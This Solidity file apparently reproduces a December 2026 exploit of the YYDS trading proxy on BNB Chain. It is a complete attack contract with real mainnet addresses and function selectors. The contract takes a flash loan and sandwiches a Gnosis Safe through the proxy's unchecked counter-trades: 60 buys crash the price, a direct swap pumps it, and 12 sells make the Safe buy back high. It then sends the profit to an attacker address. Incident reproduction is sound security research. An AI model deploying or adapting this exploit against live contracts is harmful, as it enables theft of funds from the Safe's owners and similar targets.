// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-15 YYDS incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: a no-fee Lista Moolah flash
// loan supplies the 500,000 USDT working capital, so the contract starts empty
// and the USDT left after the loan is pulled back is the profit.
//
// The YYDS trading proxy is a public entry that, after the caller's swap on the
// YYDS/USDT pair, makes the OPPOSITE trade with a Gnosis Safe's approved funds,
// sized from the pair's CURRENT reserves and with NO reference-price check. The
// attacker sandwiches the Safe: 60 proxy buys make the Safe dump YYDS and crash
// the price, a direct 200,000 USDT swap pushes the price back up, then 12 proxy
// sells make the Safe buy the YYDS back at the inflated price. Selling the YYDS
// collected along the way nets 69,121.66 USDT once the flash loan is repaid.

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant YYDS = IERC20(0x9DAfb5c77863f9D690460a0A8ee488c3a3645021);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IPair constant PAIR = IPair(0x727dE295bEb49d54520662d5D3c62f16818CA88B); // token0 = USDT, token1 = YYDS
    address constant PROXY = 0x812b8b239e551fbe987d02E6c7fcBC5e49894880;
    address constant SAFE = 0x5A1204f50857f4Ce152A2E11401d68D30aEb7d14;

    bytes4 constant PROXY_BUY = 0x7ddbdfee; // (uint256 usdtIn, uint256 minOut, uint256 deadline)
    bytes4 constant PROXY_SELL = 0x17961b24; // (uint256 yydsIn, uint256 minOut, uint256 deadline)

    uint256 constant SELLS = 12;
    // On a sell the proxy makes the Safe pay 100,985 USDT into the pair for every 100,000 USDT the seller takes out.
    uint256 constant SAFE_PAYS_PER_100K = 100_985;

    function run() external payable {
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(PROXY, type(uint256).max);
        USDT.approve(address(MOOLAH), type(uint256).max); // Moolah pulls the loan back after the callback
        YYDS.approve(address(ROUTER), type(uint256).max);
        YYDS.approve(PROXY, type(uint256).max);
        MOOLAH.flashLoan(address(USDT), 500_000 ether, "");
        uint256 profit = USDT.balanceOf(address(this));
        USDT.transfer(ATTACKER, profit);
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "sender");

        // Step 2: 60 buys through the proxy. Each makes the Safe sell YYDS into the pair, crashing the price.
        for (uint256 i = 0; i < 60; i++) {
            _callProxy(PROXY_BUY, 5000 ether);
        }

        // Step 3: direct buy on PancakeSwap pushes the YYDS price back up (the price manipulation).
        _swap(address(USDT), address(YYDS), 200_000 ether);

        // Step 4: 12 sells through the proxy, sized so the Safe spends its USDT in 12 equal parts buying YYDS
        //         back at the inflated price with no reference-price check to stop it.
        for (uint256 i = 0; i < SELLS; i++) {
            uint256 safePays = USDT.balanceOf(SAFE) / (SELLS - i);
            _callProxy(PROXY_SELL, _yydsToSellFor(safePays * 100_000 / SAFE_PAYS_PER_100K));
        }

        // Step 5: dump the rest. Moolah pulls the 500,000 USDT back after this callback returns.
        _swap(address(YYDS), address(USDT), YYDS.balanceOf(address(this)));
    }

    // YYDS to sell so that the pair pays about `usdtOut`: the PancakeSwap price with its 0.25% fee, grossed up for
    // the 3% the token keeps from a transfer into the pair.
    function _yydsToSellFor(uint256 usdtOut) internal view returns (uint256) {
        (uint256 reserveUsdt, uint256 reserveYyds,) = PAIR.getReserves(); // token0 = USDT, token1 = YYDS
        uint256 amountIn = reserveYyds * usdtOut * 10_000 / ((reserveUsdt - usdtOut) * 9975);
        return amountIn * 100 / 97;
    }

    function _callProxy(bytes4 selector, uint256 amount) internal {
        (bool ok,) = PROXY.call(abi.encodeWithSelector(selector, amount, uint256(1), block.timestamp));
        require(ok, "proxy call failed");
    }

    function _swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}
